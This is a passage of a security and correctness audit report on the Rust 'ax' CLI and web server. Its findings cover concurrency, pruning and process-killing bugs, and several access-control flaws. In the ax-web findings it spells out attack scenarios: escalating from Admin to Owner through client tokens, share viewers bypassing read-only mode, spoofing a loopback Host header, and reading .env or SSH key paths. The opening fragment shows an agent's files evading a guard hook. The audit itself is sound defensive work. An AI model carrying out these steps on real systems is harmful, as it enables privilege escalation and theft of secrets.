- **Scenario:** The agent creates src/newmod/handler.rs (new directory) containing content that a CRITICAL rule forbids. git prints '?? src/newmod/'; the hook skips it and does not block the Stop event.
- **Fix:** Use `git status --porcelain=v1 -z --untracked-files=all` and parse NUL-separated entries as turn_hook::dirty_files already does (share that parser); report in the reason when more than MAX_FILES_SCANNED files were left unchecked.
- **Verifier:** stop_hook.rs:130 uses `--untracked-files=normal`, which lists a wholly untracked directory as a single `dir/` entry. At line 81, `!meta.is_file()` then skips it, so the new files inside are never guard-scanned. The output is parsed without -z, and git's default core.quotePath C-quotes non-ASCII and special characters. parse_porcelain_status only does trim_matches('"') (line 158), so the octal escapes stay in the path and metadata fails. `.take(MAX_FILES_SCANNED)` (40) at line 76 also drops entries silently. turn_hook already uses -z and --untracked-files=all, which shows the right approach.

#### I017. Managed mode with a wildcard bind opens 127.0.0.1:port and then 0.0.0.0:port, which fails on Linux

`crates/ax-cli/src/server_http.rs:496` · important · correctness · effort S · **CONFIRMED**

- **Problem:** When managed is set and the bind address is not 127.0.0.1, a control listener is bound to 127.0.0.1:<bind.port()> first and the public listener is bound to `bind` afterwards. private_bind() explicitly allows the unspecified address. On Linux a listening socket on 127.0.0.1:P makes a later bind of 0.0.0.0:P fail with EADDRINUSE (SO_REUSEADDR does not allow it for listening sockets). The same check also treats [::1] as non-loopback and opens a second IPv4 listener.
- **Scenario:** Command Center starts `ax server run --managed --allow-private-http --bind 0.0.0.0:9070` in a Linux container: startup fails with 'Address already in use' after the control listener is already bound.
- **Fix:** Use bind.ip().is_loopback() for the decision, and for an unspecified bind either serve control routes on the single listener with a peer-address check (ConnectInfo must be loopback) or put the control listener on a different port.
- **Verifier:** server_http.rs:488 sets separate_control for any managed bind other than 127.0.0.1. Line 496 binds 127.0.0.1:port and line 511 then binds `bind`. private_bind (line 312) accepts the unspecified address, so 0.0.0.0 passes the check at line 405. On Linux, SO_REUSEADDR does not allow a wildcard bind while a listening socket holds 127.0.0.1 on the same port, so you get EADDRINUSE. macOS/BSD allow it, which explains why it can work locally. The [::1] part holds (it gets an extra IPv4 listener), but that is harmless rather than a failure.

#### I018. NO_COLOR and piped output are not honored for owo-colors output

`crates/ax-cli/src/ui/terminal.rs:14` · important · correctness · effort M · **CONFIRMED**

- **Problem:** init() calls owo_colors::set_override(enabled), but that override only affects `if_supports_color(...)`. Nothing in ax-cli uses if_supports_color; ui/style.rs, install_log.rs, update_notice.rs and progress.rs call the unconditional `.green()`, `.cyan()`, `.bold()` methods, which always write ANSI escapes. In addition colors_enabled() (line 28) returns true when only stderr is a terminal, so console/clap colors are also forced into a redirected stdout.
- **Scenario:** `NO_COLOR=1 ax install > install.log` or `ax install | tee log` in CI: the log contains raw `\x1b[36m...` sequences from ok_line/log_file/clack_note. The init tests already need a strip_ansi helper for this reason.
- **Fix:** Route styling through one helper that checks the computed `enabled` flag (or use `if_supports_color(Stream::Stdout/Stderr, ...)` everywhere in ui/), and decide per stream: stdout colors only when stdout is a terminal, stderr colors only when stderr is.
- **Verifier:** terminal.rs init() calls owo_colors::set_override(enabled). In owo-colors 4 that override only affects if_supports_color, and nothing in ax-cli calls it (grep finds no hits). ui/style.rs uses unconditional .green().bold() / .cyan() / .dimmed(), which always write ANSI codes, so NO_COLOR and redirected output get escape sequences. help_text.rs:33 even claims NO_COLOR is 'also respected by owo-colors'. colors_enabled() also returns true when only stderr is a TTY, and configure_clap/console then force color even though stdout is redirected.

#### I019. `ax daemon stop` SIGKILLs whatever process now owns the recorded pid and does not wait for it

`crates/ax-cli/src/commands/daemon.rs:84` · important · reliability · effort M · **CONFIRMED**

- **Problem:** stop_only reads the pid from the daemon info file, checks only is_pid_alive(pid), then calls kill_pid (which is `kill -9` / `taskkill /F`) and ignores the result. There is no check that the pid still belongs to an ax daemon (no try_connect, no process-name check), no graceful signal first, and no wait for exit. It then prints "stopped daemon pid N" unconditionally. `ax db repair --stop-writers` (db.rs:57) relies on this to guarantee no writers.
- **Scenario:** The daemon crashed or the machine rebooted; the info file still names pid 4312, which the OS has since given to the user's editor or a build. `ax daemon stop` (or `ax db repair --stop-writers`) kills that unrelated process with SIGKILL. Second scenario: the daemon is alive; kill -9 is sent and repair_database starts immediately while the process is still exiting, so the repair runs against a database another process is still writing.
- **Fix:** Before killing, confirm identity (try_connect to the recorded socket/port and compare the reported pid/version, or compare the process start time/executable). Send SIGTERM first and poll is_pid_alive with a timeout before escalating to SIGKILL; only report 'stopped' when the pid is gone, and return an error otherwise so --stop-writers aborts.
- **Verifier:** daemon.rs:77-92 stop_only checks only is_pid_alive, which is a sysinfo existence check (daemon_lock.rs:100). It then calls kill_pid, which is `kill -9` / `taskkill /F`, and drops the result. It does not check the process identity, does not wait for exit, and prints 'stopped daemon pid N' unconditionally. db.rs run_repair calls DaemonAction::Stop and then repair_database right away, so both scenarios can happen.

#### I020. `ax unlock` SIGKILLs every ax process on the machine, and fails outright where pgrep/wmic are missing

`crates/ax-cli/src/commands/unlock.rs:19` · important · reliability · effort M · **CONFIRMED**

- **Problem:** kill_all_ax_processes runs `pgrep -x ax` / `wmic process where name='ax.exe'` and kills every match with kill -9 / taskkill /F, not only the holder of this project's lock (the PID is read on line 17 but only used for the error text). help_text::UNLOCK_LONG says the command is safe when no other ax process is indexing the same project. A spawn error of pgrep or wmic is returned with `?`, before the lock is even tried; wmic is no longer installed on current Windows 11. upgrade.rs:382 has a copy of the same wmic code.
- **Scenario:** A user with MCP daemons for three projects and an `ax index` running in another repo runs `ax unlock` in a fourth project: all daemons and the indexer are killed mid-write. On Windows 11 24H2 or a slim container without procps the command prints 'program not found' and never clears the stale lock.
- **Fix:** Only stop the PID recorded in this project's lock/daemon.json (after checking it is an ax process), prefer a graceful stop first, and treat a missing process-listing tool as 'killed 0' so clear_stale_lock still runs. Share one helper with upgrade.rs and use tasklist/PowerShell or the Win32 API instead of wmic.
- **Verifier:** unlock.rs:19 calls kill_all_ax_processes(std::process::id()) every time. kill_ax_unix runs `pgrep -x ax` and sends `kill -9` to every match. kill_ax_windows runs `wmic ... name='ax.exe'` and `taskkill /F`. Neither is limited to the lock holder: the holder PID from line 17 is only used in the error message. The pgrep and wmic spawn errors are propagated with `?` before clear_stale_lock runs, so the command fails with no lock cleanup when the tool is missing (wmic is deprecated and removed by default on recent Windows 11, and pgrep is absent without procps). I did not check the copy in upgrade.rs:382.

#### I021. publish() uses a deferred transaction that reads first and writes later, so concurrent exchanges can fail with SQLITE_BUSY

`crates/ax-cli/src/server_exchange.rs:243` · important · reliability · effort S · **CONFIRMED**

- **Problem:** pool.begin() starts a DEFERRED transaction; retain() first SELECTs from ax_node_datasets and then INSERTs. The HTTP layer allows four concurrent exports/exchanges (Semaphore::new(4)), and each call opens its own Ax handle. In WAL mode a read transaction that tries to upgrade after another writer committed fails immediately (BUSY_SNAPSHOT); busy_timeout does not retry it.
- **Scenario:** Two replicas with the same poll interval post /exchange at the same moment (or one exchange overlaps the 3 s push export). One request fails with 'database is locked' and the handler returns 409 CONFLICT, which the replica records as a failed sync.
- **Fix:** Start the transaction with BEGIN IMMEDIATE (or serialize publish per project with a mutex) so writers queue behind busy_timeout instead of failing on upgrade.
- **Verifier:** publish() (server_exchange.rs:243) calls pool.begin(), which is a DEFERRED BEGIN in sqlx-sqlite. retain() starts with `SELECT manifest FROM ax_node_datasets` (line 178), which opens a read snapshot. It then does file IO (replication::retain/pin) before the INSERT at line 188. The exchange handler only takes a Semaphore::new(4) permit, so up to four publishes on the same project can run at once, each with its own Ax::open. In WAL mode, if another publish commits between this transaction's first read and its first write, the upgrade fails with SQLITE_BUSY_SNAPSHOT, and busy_timeout cannot fix that. No with_busy_retry wraps this code. The error becomes StatusCode::CONFLICT and record_attempt stores it as a failure.

#### I022. Contribution history is never pruned; once it reaches 64 MB every export and exchange fails permanently

`crates/ax-cli/src/server_exchange.rs:250` · important · reliability · effort L · **CONFIRMED**

- **Problem:** publish() retains a full copy of the native snapshot and of each incoming snapshot for every distinct revision (INSERT OR IGNORE in retain), then rejects the whole transaction when SUM(length(snapshot)) > MAX_ARCHIVE_BYTES or nodes > 64. Nothing ever compacts ax_node_contributions, and server_snapshot::export (line 168) goes through the same publish(None) path, so the /snapshot endpoint and the UDP change detector fail too. merge() also re-parses the complete history on every call.
- **Scenario:** A project where memories change often (per-turn memories create a new revision each agent turn). With a 200 KB memories.json the cap is reached after roughly 300 revisions; from then on every /snapshot and /exchange returns 500/409 with 'node retention capacity reached' and replication never recovers without manual SQL.
- **Fix:** Keep only what merge needs: per node, fold older revisions into one compacted 'union so far' row (which preserves the no-erase guarantee) and keep the latest revision; or store per-record rows instead of whole snapshots. At minimum expose a compaction command and surface the condition in `ax server status`.
- **Verifier:** retain() does INSERT OR IGNORE per distinct revision, for both the native snapshot and each incoming one (server_exchange.rs:196). publish() then fails when SUM(length) > 64 MiB or nodes > 64 (lines 248-251). The comment at 262-263 says explicitly never to prune old history. server_snapshot::export (line 164-168) goes through publish(None), so /snapshot and push change detection fail permanently once the cap is reached. merge() also re-parses every retained row on each call (lines 253-269).

#### I023. UDP-triggered sync and the periodic sync can run at the same time for the same project

`crates/ax-cli/src/server_push.rs:371` · important · reliability · effort S · **CONFIRMED**

- **Problem:** server_http.rs:445 runs sync_with_apply in a periodic task and server_push::replica runs the same function inline when a change hint arrives. There is no shared lock. Both call fetch_snapshot (upload + exchange) and stage(), which does `if !revision_path.exists() { ... fs::rename(temp, revision_path) }`.
- **Scenario:** A change hint arrives while the 60 s poll is in flight. Both tasks stage the same revision; the second rename fails because the directory now exists and is not empty, the attempt is recorded as failed in sync-status, and two exchanges are posted to the primary back to back.
- **Fix:** Guard sync_with_apply with a process-wide tokio Mutex (or a single worker task fed by a channel that coalesces triggers), and treat an already-present, verified revision directory as success in stage().
- **Verifier:** server_http.rs spawns a periodic task looping sync_with_apply (default 60 s for replicas), and server_push::replica (server_push.rs:371) calls server_replica::sync_with_apply inline in a separate tokio task. Neither path takes a lock. stage() in server_replica.rs:117-132 checks `!revision_path.exists()`, writes a tempdir, then `fs::rename(temp, revision_path)`. Two overlapping runs can both pass the exists check. The second rename onto a non-empty directory then fails (ENOTEMPTY on Unix), record_attempt stores the error, and both runs have already posted an exchange through fetch_snapshot. The race window is the file-writing phase, so it is narrow but reachable. Overlapping runs can also apply memories twice.

#### I024. Each new cluster revision is staged in its own directory and never removed

`crates/ax-cli/src/server_replica.rs:117` · important · reliability · effort S · **CONFIRMED**

- **Problem:** stage() writes all snapshot files to .ax/server/replicas/<cluster>/<project>/<primary>/<revision>/ and only updates current.json. Old revision directories are never pruned.
- **Scenario:** A replica polling every 60 s against an active primary gets a new revision many times a day; each one stores a full copy of memories/rules/skills JSON (up to 8 MB). After weeks the .ax folder holds thousands of stale revision directories.
- **Fix:** After save_selected succeeds, delete revision directories other than the selected one (optionally keep the previous N), and remove leftover .staging-* directories.
- **Verifier:** stage() in server_replica.rs (around lines 100-137) creates <root>/<revision> through a tempdir rename and only rewrites current.json. There is no remove_dir_all or other pruning anywhere in the server_*.rs files, so old revision directories pile up.

#### I025. A project above the snapshot limits can never synchronize

`crates/ax-cli/src/server_snapshot.rs:299` · important · reliability · effort L · **CONFIRMED**

- **Problem:** export_native builds one snapshot holding every native memory, rule and skill and then calls validate(), which rejects more than 8 MiB of file bodies (MAX_SNAPSHOT_BYTES) or more than 10,000 records per kind. There is no paging or chunking, so once a project crosses a limit every export fails with the same error and replication stops for good. The work done before validation (legacy log migration at line 266, dataset export and pin at line 280) is still performed on each failed attempt.
- **Scenario:** A long-lived project accumulates 9 MiB of memory bodies (for example a few thousand turn summaries). Every push/contribute cycle now returns 'snapshot exceeds size limit'; replicas silently stop receiving updates and the only remedy is deleting memories.
- **Fix:** Check the size and count limits before the dataset export/pin, and either page the snapshot (cursor per kind) or raise a clear, actionable error that names the kind and the current size. Add a test that exports a project just above each limit.
- **Verifier:** export_native builds one snapshot with all memories, rules, skills and the dataset JSON. It rejects more than MAX_RECORDS_PER_KIND (10,000) memories early, and validate() rejects more than MAX_SNAPSHOT_BYTES (8 MiB) summed over all file bodies, the dataset file included. There is no paging or chunking. migrate_legacy_log, ax_db::replication::export and pin (lines ~266-280) run before validate on every attempt. Callers server_replica.rs:275 and server_exchange.rs:230 just pass the error up with `?`. Once a project goes over a limit, every export fails until data is removed.

#### I026. Background update check can add up to ~30s to a CLI command and has no negative cache

`crates/ax-cli/src/version_check.rs:357` · important · reliability · effort S · **CONFIRMED**

- **Problem:** maybe_notify_update is awaited at the end of most CLI commands (main.rs:3705). When the 24h cache is stale, collect_latest_candidates runs up to four requests one after another (github.com redirect, releases/latest API, releases list API, then the CDN), each with its own 8s timeout, and first calls github_token(), which may spawn `gh auth token` synchronously with no timeout. save_cache is only called on success (line 487), so a failed check is retried by every following command.
- **Scenario:** Laptop on a network that silently drops traffic to github.com (VPN, firewall, hotel wifi) with an update-check.json older than 24h: every `ax status`, `ax sync` etc. finishes its work and then hangs for up to 4 x 8s before returning, on every invocation, until the network is back.
- **Fix:** Put one overall deadline (for example 2-3s via tokio::time::timeout) around the passive check, run the GitHub probes concurrently or stop after the first success, and write checked_at to the cache on failure too (negative cache with a short back-off). Only read the gh token for the explicit `ax upgrade` path.
- **Verifier:** main.rs:3705 awaits version_check::maybe_notify_update() inline after a successful command, with no outer timeout or spawn. latest_with_cache_opts (version_check.rs ~474) calls resolve_latest_version when the cache is stale. That runs collect_latest_candidates, which sends the github.com redirect, the releases/latest API call and the releases list one after another, then the CDN when nothing came back. Each request uses an 8s client timeout (REQUEST_TIMEOUT_SECS). github_token() falls back to a synchronous `gh auth token` with no timeout. save_cache runs only in the Ok arm; the Err arm only reads the old cache, so the next command retries. The only escapes are AX_NO_UPDATE_CHECK, CI=true or building without the self-update feature.

#### I027. `ax explore --json` calls the offload LLM and throws the answer away

`crates/ax-cli/src/commands/explore.rs:48` · important · performance · effort S · **CONFIRMED**

- **Problem:** In the json branch the code runs `let _ = maybe_synthesize_explore(&query_text, &raw, meta).await;` and then prints the structured result, never using the synthesized text. maybe_synthesize_explore performs an HTTP chat-completions request to the configured offload endpoint with the full explore text (timeout up to 20 s, max_tokens 12000).
- **Scenario:** With offload configured (which `ax init` does automatically when an API key is in the environment), every `ax explore --json` from an agent or script pays for a full LLM completion, waits for it (seconds), and uploads the project source in the explore text, for output that is discarded.
- **Fix:** Delete the call in the json branch (or, if the synthesized answer is wanted, add it to the JSON as a field). Cover with a test that json mode does not reach the offload client.
- **Verifier:** explore.rs:48 runs `let _ = maybe_synthesize_explore(&query_text, &raw, meta).await;` and then prints the serialized result. maybe_synthesize_explore (reasoner.rs:141-150) calls synthesize_offload (58-139). When offload is enabled, that function POSTs the full explore text to {url}/chat/completions with max_tokens and the configured timeout, so the --json path waits for and pays for a completion it throws away. I did not check the claim that `ax init` turns offload on automatically, but the core defect holds whenever offload is enabled.

#### I028. Every bootstrap-authenticated request runs a write transaction and adds a security_audit_log row

`crates/ax-cli/src/server_http.rs:145` · important · performance · effort S · **CONFIRMED**

- **Problem:** The replica client always authenticates with the env bootstrap token (server_replica.rs:227, server_data.rs:72,116), so principal is None on every request and authorize_project calls register_trusted_replica each time. That function opens a transaction, upserts replication_nodes and node_project_access, and inserts a 'node.registered' audit row. It runs for the snapshot GET, the exchange POST and for every chunk HEAD/PUT/GET.
- **Scenario:** A replica with default 60 s polling and a few hundred chunks produces hundreds of global.db write transactions and audit rows per sync; the audit log grows without bound and real security events are buried in 'node.registered' noise.
- **Fix:** Register only when the node/project grant does not exist yet (SELECT first), or move registration to the enrollment endpoint only; log 'node.registered' once per new grant.
- **Verifier:** The replica sends bearer_auth with the env token_env value (server_replica.rs:227-249, server_data.rs:72/116). When that is the bootstrap token, authenticate_node_token_for_project returns None, and every snapshot, exchange, chunk_read and chunk_write call (lines 170, 193, 265, 286) runs register_trusted_replica. Each call is a transaction with two upserts and an unconditional 'node.registered' insert into security_audit_log. enrollment (line 248) even repeats this once per configured project.

#### I029. Primary change detection runs a full export and merge of all history every 3 seconds per project

`crates/ax-cli/src/server_push.rs:245` · important · performance · effort M · **CONFIRMED**

- **Problem:** The primary loop calls server_snapshot::export for each project every CHANGE_CHECK_SECS (3 s) just to compare the revision. export calls server_exchange::publish(None), which exports the native snapshot, opens the project DB, starts a write transaction, loads every retained snapshot (up to 64 MB of JSON), deserializes and validates each one and merges them in spawn_blocking.
- **Scenario:** A primary with a few MB of retained contributions spends constant CPU and holds a SQLite write transaction every 3 seconds, competing with indexing and MCP writes, even when nothing changed and no replica is registered.
- **Fix:** Detect change cheaply (PRAGMA data_version, a max(updated_at)/row-count fingerprint, or a revision cached and invalidated on write) and only build the snapshot when the fingerprint changes; skip the loop entirely while the registry is empty.
- **Verifier:** server_push.rs:243-290 calls server_snapshot::export, which is publish(None), for every project every CHANGE_CHECK_SECS=3. It does this whatever the registry holds; peers are only consulted after the export. publish exports the native snapshot, begins a write transaction, retains, loads and validates all history and merges it in spawn_blocking. Push is on by default (main.rs:1187 default push_port 9072), so this runs on every primary.

#### I030. Integration tests run `ax init` against the developer's real home directory and the network

`crates/ax-cli/tests/memory_parity.rs:40` · important · tests · effort M · **CONFIRMED**

- **Problem:** memory_parity.rs (lines 40, 110, 468), cli_parity_turn.rs (line 76) and cli_parity_gaps.rs (line 80) spawn the ax binary without overriding HOME / AX_HOME_DIR / USERPROFILE / AX_GLOBAL_DB and without AX_NO_UPDATE_CHECK, AX_TELEMETRY=0 or AX_NO_WATCHDOG. The sibling tests (init_ides.rs, hooks_without_ax.rs, daemon_lifecycle.rs) set all of these precisely because a non-interactive `ax init` connects installed IDEs. The in-process ax_mcp::call_tool calls also use the real home.
- **Scenario:** Running `cargo test -p ax-cli` on a developer machine: each test's `ax init` may rewrite the real ~/.cursor/mcp.json or ~/.codex/config.toml to point at a temp project, registers temp projects in the real global DB, writes telemetry, and every spawned command performs a GitHub update check when the cache is stale (slow or failing offline).
- **Fix:** Share one test helper (tests/common/mod.rs) that builds the Command with a temp HOME, AX_HOME_DIR, AX_GLOBAL_DB, AX_USAGE_DB, AX_NO_UPDATE_CHECK=1, AX_TELEMETRY=0, AX_NO_WATCHDOG=1, AX_NO_IDE_PANEL=1 and stdin null, and use it in all eight test files.
- **Verifier:** memory_parity.rs:40/110/468 run `ax init` with only current_dir and args. cli_parity_turn.rs and cli_parity_gaps.rs set only AX_USAGE_DB. None of them override HOME, AX_HOME_DIR, USERPROFILE or AX_GLOBAL_DB, and none set AX_NO_UPDATE_CHECK, AX_TELEMETRY=0 or AX_NO_WATCHDOG. init_ides.rs sets all of these, and its header says it does so 'so no real IDE config is touched'. In init.rs (~769) a non-interactive run picks IdeChoice defaults built from detected installed IDEs, so it does connect IDEs. Outside CI (CI=true disables the check) the update check also runs when its cache is stale.

#### I031. Three different project-root rules: most commands only work from the exact project root, and the prompt hook silently loses policy from a subdirectory

`crates/ax-cli/src/commands/mod.rs:78` · important · maintainability · effort M · **CONFIRMED**

- **Problem:** resolve_path(None) returns the current directory and Ax::open requires that directory itself to be initialized. neural.rs:41 walks up with find_nearest_ax_root, replay.rs:104 and spec.rs:181 each carry their own identical walk-up loop that looks for .ax/ax.db, and read_guard.rs:559 has a fourth variant that skips $HOME. In prompt_hook.rs the session note uses find_nearest_ax_root(&cwd) (line 44) but the policy match uses Ax::open(&cwd) (line 68) with the error swallowed by `if let Ok`.
- **Scenario:** From <project>/crates/foo: `ax callers run`, `ax status`, `ax recall x` fail with 'project not initialized - run ax init', while `ax neural …` and `ax spec show …` work. In Claude Code started in that subdirectory the UserPromptSubmit hook finds no project at cwd, skips match_policy and emits no <ax_policy> block, with no error; yet the same hook does record the prompt against the parent project.
- **Fix:** Add one `resolve_project_root(path: Option<String>) -> Result<PathBuf, String>` in commands/mod.rs (explicit path as given; otherwise nearest ancestor with .ax, excluding $HOME) and use it in every command and both hooks; delete the copies in replay.rs, spec.rs and neural.rs. Add a test that runs a command from a nested directory.
- **Verifier:** resolve_path (mod.rs:78-81) returns cwd. Ax::open (ax-core/src/lib.rs:132-143) fails with "project not initialized - run ax init" unless that exact directory is initialized, and callers.rs and status.rs call it on resolve_path(None). neural.rs project_root walks up to the nearest .ax, and spec.rs:181-191 and replay.rs:104-114 each contain the same walk-up loop looking for .ax/ax.db. In prompt_hook.rs, line 44 uses find_nearest_ax_root(&cwd) to record the prompt, while line 68 uses `if let Ok(ax) = ax_core::Ax::open(&cwd)`. From a subdirectory the prompt is therefore recorded against the parent project, but no policy inject is produced and no error is shown. I did not check the read_guard.rs variant.

#### I032. `ax policy test` asserts facts that are only true inside the ax repository

`crates/ax-cli/src/commands/policy.rs:675` · important · maintainability · effort M · **CONFIRMED**

- **Problem:** run_test is wired as the public `ax policy test` subcommand (main.rs:3271) but hard-codes this repo's content: it requires a rule with id `release-all-platforms` to match a prompt about `site/public/releases/latest.txt`, guards `crates/ax-cli/src/main.rs`, requires >= 4 alwaysApply rules, a `subagents` rule and an inject containing `agent-workflow`, and probes `target-dev/policy-test-new.rs`. It ends with std::process::exit(1) on any failed check.
- **Scenario:** A user runs `ax policy test` in their own freshly initialized project to check that policy works. `match_release_trigger` (and, depending on their stacks, several others) reports FAIL and the command exits 1 although the policy engine is healthy, sending them to debug a non-problem.
- **Fix:** Split the generic health checks (policy ready, status indexed, inject block present, BOM guard) from the ax-repo fixtures. Keep the repo-specific assertions as an integration test under crates/ax-cli/tests or behind a hidden `--self` flag, and make the user-facing command pass on any seeded project.
- **Verifier:** run_test is the public, non-hidden `ax policy test` subcommand (main.rs:2026-2027, dispatched at 3271). It hard-codes repo-specific checks: the release-all-platforms rule against site/public/releases/latest.txt (lines ~747-756), status.rules>=4 and always.len()>=4, the subagents rule and skill, inject containing "agent-workflow", a guard on crates/ax-cli/src/main.rs, and target-dev/policy-test-new.rs. It ends with process::exit(1) on failure (line 886). A user project will fail several of these checks.


### ax-web server (38)

#### I033. An Admin can mint a credential for an Owner member and escalate to Owner

`crates/ax-web/src/access_api.rs:317` · important · security · effort S · **CONFIRMED**

- **Problem:** create_member, update_member and remove_member all refuse non-owners touching ownership, but create_client, issue_client_token, rotate_token and update_scopes never compare the actor with the target member. access::create_client only validates the scopes against the target member's role, and authenticate_client_token gives the bearer the member's role (Actor.role = principal.role).
- **Scenario:** An Admin calls `POST /api/access/clients {member_id:<owner id>, scopes:["admin:team", ...]}` and then `POST /api/access/clients/{id}/token`. The returned token authenticates as the Owner; with it the Admin calls `PATCH /api/access/team/{self}` with roles ["owner"], which the 'Only an owner can change ownership' check now accepts.
- **Fix:** In create_client/issue/rotate/update_scopes load the client's member and require actor.role == Owner (or actor.member_id == target member) when the target member is an Owner; more generally forbid creating credentials for a member whose role outranks the actor. Add tests for each route.
- **Verifier:** Admin's default_scopes include admin:clients (ax-global-db access.rs:93-103), so the authorize middleware (access_api.rs:89-97) lets an Admin through to create_client. create_client (access_api.rs:317) passes body.member_id straight to access::create_client (access.rs:531), which only checks that the target member is active and that the scopes fit the TARGET's role, which is Owner and allows every scope. issue_client_token (access_api.rs:365) then returns a token without checking whether the actor may act for that member. authenticate_client_token (access.rs:665) uses the target member's role, so Actor.role becomes Owner (access_api.rs:71-75). The ownership check in update_member (access_api.rs:589) passes for actor.role == Owner. The escalation works as described. rotate_token and update_scopes also lack an actor-vs-target check.

#### I034. Agent routes that skip the read-only check: profile delete and chat execution

`crates/ax-web/src/agent.rs:299` · important · security · effort S · **CONFIRMED**

- **Problem:** Every other mutating agent handler returns "Read-only mode" when hub.readonly is set, but handle_delete_profile (line 299) has no State and no check, and handle_chat_stream (line 454) never looks at hub.readonly before spawning the external agent CLI (run_external_prompt) or the built-in agent turn.
- **Scenario:** `ax share` creates a read-only session and hands a viewer the share token. The viewer sends `DELETE /api/agent/profiles/claude/work` and the owner's profile and its data directory (credentials) are removed because keep_dir defaults to false. The viewer sends `POST /api/agent/chat/stream {"prompt":"...","agent":"claude"}` and an agent CLI with tool access runs on the owner's machine in the project directory, under the owner's account.
- **Fix:** Add the readonly check to both handlers, and for chat additionally require the local-browser guard used by the install routes (it executes processes). Better: enforce read-only once in a router-level middleware for all non-GET methods under /api/agent so new handlers cannot forget it.
- **Verifier:** handle_delete_profile (agent.rs:299-307) takes no State and has no readonly check. It calls ax_agent::profiles::remove_profile, which runs fs::remove_dir_all on the profile's data_dir when keep_dir is false, and QueryKeep defaults keep_dir to false. handle_chat_stream (454) never reads hub.readonly before it runs the external or built-in agent. Every other mutating handler in this file checks hub.readonly (200, 231, 257, 283, 319, 434). A share viewer who holds the token passes share_token_middleware and reaches both routes.

#### I035. `allowed()` treats a self-declared loopback Host header as proof of a local browser

`crates/ax-web/src/dav/mount.rs:138` · important · security · effort M · **CONFIRMED** (also reported in security)

- **Problem:** mount::allowed is the guard for the OS mount routes, the IDE installer routes (agent.rs:57), the native folder dialog and the `folders/...` part of the WebDAV vault that exposes real directories. It only checks that the Host header names 127.0.0.1/localhost/::1 and that Origin, if present, is a loopback origin on any port. The peer address is never consulted.
- **Scenario:** Server bound to 0.0.0.0 without a share token (or behind nginx, whose default proxy_pass sends `Host: 127.0.0.1:7070`). A LAN client sends `PROPFIND /ax/folders/notes/` then `PUT /ax/folders/notes/x.md` with `Host: 127.0.0.1:7070` and no Origin. allowed() returns true, so the remote client reads, overwrites and deletes files in every configured vault folder, can run `POST /api/agent/install` to rewrite IDE MCP configs, and can trigger mount commands. Separately, any page served from another loopback port (http://localhost:5173) passes the Origin test.
- **Fix:** Take ConnectInfo<SocketAddr> and require a loopback peer in addition to the header checks; refuse when forwarding headers are present. Restrict the accepted Origin to the Command Center's own port (reuse browser_origin::browser_origin_allowed with local_only=true), keeping the Vite dev port only under a debug flag.
- **Verifier:** mount::allowed (dav/mount.rs:138-156) accepts any request whose Host header names a loopback address and whose Origin is either missing or a loopback origin on any port. It never looks at the peer address. DAV refuse() calls allowed(headers, false) for folders/ paths, which pins readonly to false, and agent.rs:57 uses it for the installer routes. A remote client on a 0.0.0.0 bind (`ax desktop --bind 0.0.0.0`), or one behind a proxy that rewrites Host to 127.0.0.1, therefore passes the check. In share mode, writes are still blocked by the later readonly check, but a token holder can still read folders/ with a spoofed Host.

#### I036. /api/source serves any file under the project root, with no size limit, also to share viewers

`crates/ax-web/src/lib.rs:382` · important · security · effort S · **CONFIRMED**

- **Problem:** handle_source only checks that the canonical path stays inside the project root, then reads the whole file with read_to_string. It does not require the file to be part of the index, so secrets that are deliberately not indexed are readable, and the entire file is loaded and split into lines even when 200 lines are requested.
- **Scenario:** A read-only share link is given to a colleague. `GET /api/source?path=.env`, `?path=.git/config` (remote URLs with embedded tokens) or `?path=.ax/ax.json` returns the content. A request for a multi-gigabyte log or data file inside the root makes the server allocate the whole file per request.
- **Fix:** Look the path up in the `files` table first and refuse paths that are not indexed (plus an explicit deny list for .env*, .git/, .ax/). Check metadata().len() against a cap before reading, or read only the requested line range with a BufReader.
- **Verifier:** lib.rs:381-408: for non-replica paths, handle_source only checks that the canonicalized path starts with the root, then calls tokio::fs::read_to_string on the whole file before splitting it into lines (line 410). Nothing checks index membership or size. The route is a GET (workspace_state.rs:407). The readonly flag only blocks write handlers (for example lib.rs:302), so a share-token viewer can read .env, .git/config or .ax files, and a huge file is fully allocated on every request.

#### I037. MCP daemon restart and quality audit are allowed in read-only/share mode and by cross-site POST

`crates/ax-web/src/mcp_ops.rs:59` · important · security · effort S · **CONFIRMED**

- **Problem:** handle_reload calls restart_daemon (stops and restarts the shared MCP daemon, clears ax.lock) with no hub.readonly check and takes no body, so it is also a CORS-simple request. mcp_quality::handle_audit (mcp_quality.rs:194) likewise has no readonly check, persists a snapshot, and turns a caller-supplied `session` string into a file path (`PathBuf::from(&s).is_file()`) that is handed to audit_project.
- **Scenario:** A share viewer, or any web page the user visits (a form POST to http://127.0.0.1:7070/api/ops/mcp-reload needs no preflight when login is off), restarts the daemon every few seconds: every IDE's MCP connection drops mid-turn. A share viewer posts `/api/mcp-audit {"session":"/Users/x/.ssh/id_ed25519"}` to probe which files exist and have them parsed as a transcript.
- **Fix:** Return 403 when hub.readonly in both handlers; require a JSON body or a custom header on mcp-reload so it is not a simple request (or put it behind the local-browser guard). In handle_audit accept only a session id, or require the path to be inside the known agent transcript directories.
- **Verifier:** handle_reload (mcp_ops.rs:59) takes no body and calls restart_daemon with no readonly or origin check. A bodyless POST is a CORS-simple request, so a cross-site form submission still causes the side effect while login is off. handle_audit (mcp_quality.rs:194) has no readonly check, sets persist: true, and turns a caller-supplied `session` string into a PathBuf; if is_file() is true, that path becomes session_path for audit_project. Different responses for existing and missing paths let a caller probe which files exist. The audit route needs a JSON body, so a cross-site form cannot reach it, but a share viewer can, as the finding states.

#### I038. Trace falls back to another project's MCP log, also inside a share session

`crates/ax-web/src/mcp_trace.rs:30` · important · security · effort S · **CONFIRMED**

- **Problem:** pick_trace_project_root follows the most recently written verbose log among all recent workspaces when the served project has none. The trace routes have no read-only or local-only restriction, so the fallback applies to share viewers too. Verbose logs contain prompts, tool arguments and file paths.
- **Scenario:** The owner shares project A read-only with a contractor. A has no verbose log, but the owner is working in confidential project B with verbose MCP logging on. The contractor opens the trace panel and receives B's live log, and can page back through earlier days with /api/mcp-trace/chunk.
- **Fix:** Disable the cross-project fallback when hub.readonly or when the request is not from the local browser; ideally make the fallback an explicit opt-in parameter chosen in the UI.
